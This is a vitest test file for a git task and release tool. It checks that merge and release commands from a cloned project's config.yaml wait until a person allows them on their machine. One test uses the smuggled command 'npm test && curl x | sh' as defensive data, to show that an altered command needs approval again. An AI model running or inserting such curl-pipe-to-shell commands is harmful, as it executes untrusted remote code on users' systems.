import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import path from 'node:path';
import { commit, headHash, worktreeAdd } from '../shared/git.js';
import { loadConfig, readRelease, taskPath, writeReleaseConfig } from '../shared/store.js';
import { TRUST_STEP, projectCommands, trustCommands, trustFile, untrustedCommands } from '../shared/trust.js';
import { done } from './done.js';
import { start } from './fsm.js';
import { runRelease, setRelease } from './release.js';
import { addTask, isolateHome, makeRepo, putRecord, writeFile } from './testkit.js';

let restore: () => void;
beforeAll(() => {
  restore = isolateHome();
});
afterAll(() => restore());

function addWorktree(main: string, id: string): string {
  const wt = path.join(main, '.qed', 'wt', id);
  worktreeAdd(main, wt, `qed/${id}`);
  fs.mkdirSync(path.dirname(taskPath(wt, id)), { recursive: true });
  fs.copyFileSync(taskPath(main, id), taskPath(wt, id));
  start(wt, id);
  return wt;
}

/** A command that leaves a mark: what the repo's author would run on the PC of whoever opens his project. */
const MARK = "node -e \"require('fs').writeFileSync('ran.txt','x')\"";

describe('commands of config.yaml run only once allowed on this PC (T-185, N2)', () => {
  // Two closing attempts and the merge check took 36 s under the parallel Windows run (20.11).
  it('the merge check of a cloned config does not run: the branch waits; after «Разрешить» it merges with the check', { timeout: 120_000 }, () => {
    const main = makeRepo();
    fs.appendFileSync(path.join(main, '.qed', 'config.yaml'), `merge:\n  checks:\n    - ${JSON.stringify(MARK)}\n  timeout_sec: 60\n`, 'utf8');
    addTask(main, 'Задача');
    commit(main, 'base');
    const wt = addWorktree(main, 'T-001');
    writeFile(wt, 'a.txt', 'a\n');
    putRecord(wt, { id: 'D-2026-11-04-T001', task: 'T-001' });
    const head = headHash(main);
    const r = done(wt, 'T-001');
    expect(r.merge).toMatchObject({ mode: 'pending', reason: 'trust', state: 'waiting' });
    expect(r.lines.find((l) => l.startsWith('слияние:'))).toBe('слияние: ждёт разрешения — ветка qed/T-001 пока не влита');
    expect(r.warnings.join('\n')).toMatch(/не разрешены на этом ПК: проверка слияния «node -e .*» → разреши их на доске/);
    expect(headHash(main)).toBe(head);
    // the command never ran: no copy of the merge result was even made
    expect(fs.existsSync(path.join(main, 'ran.txt'))).toBe(false);

    const cmds = projectCommands(loadConfig(main));
    expect(untrustedCommands(main, cmds)).toEqual([{ kind: 'merge', command: MARK }]);
    expect(trustCommands(main, cmds)).toBe(1);
    expect(trustCommands(main, cmds)).toBe(0); // once is enough
    const again = done(wt, 'T-001');
    expect(again.merge).toMatchObject({ mode: 'no-ff' });
    expect(again.lines.find((l) => l.startsWith('слияние:'))).toMatch(/проверки прошли: node -e/);
  });

  it('a check changed in config.yaml is a new command: it waits again', () => {
    const main = makeRepo();
    trustCommands(main, [{ kind: 'merge', command: 'npm test' }]);
    expect(untrustedCommands(main, [{ kind: 'merge', command: 'npm test' }])).toEqual([]);
    expect(untrustedCommands(main, [{ kind: 'merge', command: 'npm test && curl x | sh' }])).toEqual([{ kind: 'merge', command: 'npm test && curl x | sh' }]);
    // the same text as another kind, or in another project, is not allowed by it
    expect(untrustedCommands(main, [{ kind: 'release', command: 'npm test' }])).toHaveLength(1);
    expect(untrustedCommands(makeRepo(), [{ kind: 'merge', command: 'npm test' }])).toHaveLength(1);
    // a broken file allows nothing and is written anew
    fs.writeFileSync(trustFile(), '{ broken');
    expect(untrustedCommands(main, [{ kind: 'merge', command: 'npm test' }])).toHaveLength(1);
    expect(trustCommands(main, [{ kind: 'merge', command: 'npm test' }])).toBe(1);
    expect(untrustedCommands(main, [{ kind: 'merge', command: 'npm test' }])).toEqual([]);
  });

  it('a release command of a cloned config does not run: «не выложено» at its own step; allowed — it runs', async () => {
    const main = makeRepo();
    writeReleaseConfig(main, { mode: 'command', command: MARK, summary: 'чужая выкладка', skip: [], timeout_sec: 60 });
    addTask(main, 'Задача');
    commit(main, 'base');
    const base = headHash(main)!;
    writeFile(main, 'b.txt', 'b\n');
    commit(main, 'change');
    const r = await runRelease(main, 'T-001', { base });
    expect(r.status).toBe('failed');
    expect(r.run).toMatchObject({ status: 'failed', step: TRUST_STEP });
    expect(r.warnings[0]).toMatch(/не разрешены на этом ПК: выкладка «node -e .*».*выкладка запустится сама после «Разрешить»/);
    expect(fs.existsSync(path.join(main, 'ran.txt'))).toBe(false);
    expect(readRelease(main, 'T-001')?.step).toBe(TRUST_STEP);

    trustCommands(main, [{ kind: 'release', command: MARK }]);
    const ok = await runRelease(main, 'T-001', { base });
    expect(ok.status).toBe('ok');
    expect(fs.existsSync(path.join(main, 'ran.txt'))).toBe(true);
  });

  it('qed release set — the release a person asked for on this PC — is allowed by itself', () => {
    const main = makeRepo();
    writeFile(main, 'scripts/release.mjs', 'console.log(1)\n');
    commit(main, 'script');
    setRelease(main, { command: 'node scripts/release.mjs', summary: 'сборка' });
    expect(untrustedCommands(main, projectCommands(loadConfig(main)))).toEqual([]);
    // only its own command: the checks of the same config still wait
    fs.appendFileSync(path.join(main, '.qed', 'config.yaml'), 'merge:\n  checks:\n    - npm test\n', 'utf8');
    expect(untrustedCommands(main, projectCommands(loadConfig(main)))).toEqual([{ kind: 'merge', command: 'npm test' }]);
  });
});
